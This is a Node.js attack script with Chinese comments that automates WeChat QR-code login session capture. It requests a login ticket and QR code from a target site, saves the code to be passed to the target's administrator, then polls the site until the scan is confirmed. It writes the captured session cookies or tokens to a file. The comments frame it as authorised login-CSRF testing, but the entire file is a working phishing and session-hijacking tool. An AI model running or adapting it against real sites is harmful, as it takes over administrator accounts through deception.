#!/usr/bin/env node
// wechat_qr_login.mjs — 微信扫码登录会话捕获（登录 CSRF / 二维码钓鱼验证）
// 原理：由本脚本向目标的微信登录接口申请 ticket 与二维码；把二维码/链接交给目标管理员用微信扫码确认后，
// 本脚本轮询 poll 接口即可捕获该会话（Cookie / token）。适用于已授权测试、需要验证扫码登录流程是否存在会话固定/登录 CSRF 的场景。
// 用法:
//   node tools/attacks/wechat_qr_login.mjs https://target [--login /v1/admin/wechat/login] [--poll /v1/admin/wechat/poll] --out-dir wechat-qr --wait 180
//   node tools/attacks/wechat_qr_login.mjs https://target --login /... --poll /... --no-poll
import { mkdirSync, writeFileSync } from "node:fs";
import { join } from "node:path";

const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";

function parseArgs(argv) {
  const o = { url: "", login: "", poll: "", outDir: "wechat-qr", wait: 180, interval: 2, noPoll: false };
  const a = argv.slice(2);
  for (let i = 0; i < a.length; i += 1) {
    const t = a[i];
    if (t === "--login") o.login = a[++i] || "";
    else if (t === "--poll") o.poll = a[++i] || "";
    else if (t === "--out-dir") o.outDir = a[++i] || "wechat-qr";
    else if (t === "--wait") o.wait = Math.max(5, Number(a[++i]) || 180);
    else if (t === "--interval") o.interval = Math.max(0.5, Number(a[++i]) || 2);
    else if (t === "--no-poll") o.noPoll = true;
    else if (!t.startsWith("--") && !o.url) o.url = t;
  }
  return o;
}
const args = parseArgs(process.argv);
if (!args.url || !/^https?:\/\//i.test(args.url)) {
  console.error("用法: node tools/attacks/wechat_qr_login.mjs <http(s)://target> [--login /v1/admin/wechat/login] [--poll /v1/admin/wechat/poll] [--out-dir dir] [--wait 180] [--interval 2] [--no-poll]");
  process.exit(2);
}
const origin = new URL(args.url).origin;
const LOGIN_DEFAULTS = ["/v1/admin/wechat/login", "/api/wechat/login", "/wechat/login"];
const POLL_DEFAULTS = ["/v1/admin/wechat/poll", "/api/wechat/poll", "/wechat/poll"];

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

async function postJson(path, body, timeoutMs = 12000) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), timeoutMs);
  try {
    const res = await fetch(origin + path, {
      method: "POST",
      headers: {
        "user-agent": UA, "content-type": "application/json", accept: "application/json",
        "x-hoxio-admin-request": "1", "x-requested-with": "XMLHttpRequest",
        origin, referer: origin + "/",
      },
      body: JSON.stringify(body === undefined ? {} : body),
      redirect: "manual",
      signal: ctl.signal,
    });
    const text = await res.text();
    let json = null;
    try { json = JSON.parse(text); } catch { json = null; }
    let setCookie = [];
    try {
      if (typeof res.headers.getSetCookie === "function") setCookie = res.headers.getSetCookie();
      else if (res.headers.get("set-cookie")) setCookie = [res.headers.get("set-cookie")];
    } catch { setCookie = []; }
    return { ok: true, status: res.status, text, json, setCookie };
  } catch (e) {
    return { ok: false, status: 0, text: "", json: null, setCookie: [], error: String((e && e.message) || e) };
  } finally {
    clearTimeout(timer);
  }
}

const loginCandidates = args.login ? [args.login] : LOGIN_DEFAULTS;
let loginRes = null, loginPath = "";
for (const p of loginCandidates) {
  const r = await postJson(p, {});
  if (r.ok && r.status >= 200 && r.status < 300 && r.json && r.json.ticket) { loginRes = r; loginPath = p; break; }
}
if (!loginRes) {
  console.error("wechat login endpoint not found (tried: " + loginCandidates.join(", ") + ") — pass --login <path>");
  process.exit(1);
}
const ticket = String(loginRes.json.ticket || "");
const qr = String(loginRes.json.qr_svg || "");
const link = String(loginRes.json.link || "");
const expiresAt = loginRes.json.expires_at || "";
const pollPath = args.poll || POLL_DEFAULTS.find((p) => /\/v\d+\//.test(loginPath) && p.includes("/v1/admin/")) || POLL_DEFAULTS[0];

mkdirSync(args.outDir, { recursive: true });
if (qr) writeFileSync(join(args.outDir, "qr.svg"), qr, "utf8");
writeFileSync(join(args.outDir, "ticket.json"), JSON.stringify({ origin, loginPath, pollPath, ticket, link, expires_at: expiresAt, createdAt: new Date().toISOString() }, null, 2) + "\n", "utf8");

console.log(`WECHAT-QR origin=${origin} login=${loginPath} ticket=${ticket.slice(0, 12)}... expires_at=${expiresAt}`);
console.log(`qr: ${join(args.outDir, "qr.svg")}`);
if (link) console.log(`link: ${link}`);
console.log("让目标管理员用微信扫码并确认（该二维码对应的会话由本脚本持有）；确认后脚本会轮询拿到会话。");
if (args.noPoll) process.exit(0);

const deadline = Date.now() + args.wait * 1000;
let last = null;
let state = "waiting";
let session = null;
while (Date.now() < deadline) {
  await sleep(args.interval * 1000);
  const r = await postJson(pollPath, { ticket });
  last = r;
  const j = r.json || {};
  const cookies = (r.setCookie || []).map((c) => String(c).split(";")[0].trim()).filter(Boolean);
  const cookieHeader = cookies.join("; ");
  const st = String(j.state || j.status || j.code || (r.ok ? "" : "err")).toLowerCase();
  console.log(`poll -> status=${r.status} state=${st || "-"}` + (j && j.message ? " msg=" + String(j.message).slice(0, 60) : "") + (cookieHeader ? " COOKIE_SET" : ""));
  if (st) state = st;
  if (cookieHeader || /confirmed|confirmed_login|ok|success|authenticated|logged_in|done/.test(st)) {
    session = { state: st || "confirmed", cookie: cookieHeader, response: j, status: r.status, capturedAt: new Date().toISOString() };
    break;
  }
  if (/expired|failed|rejected|invalid/.test(st)) break;
}
if (session) {
  writeFileSync(join(args.outDir, "session.json"), JSON.stringify({ ticket, ...session }, null, 2) + "\n", "utf8");
  console.log(`WECHAT-SESSION-CAPTURED state=${session.state} cookie=${session.cookie ? session.cookie.slice(0, 40) + "..." : "(none in body)"} -> ${join(args.outDir, "session.json")}`);
} else {
  console.log(`WECHAT-QR-TIMEOUT state=${state} waited=${args.wait}s lastStatus=${last ? last.status : "-"} (QR not confirmed)`);
  process.exit(1);
}
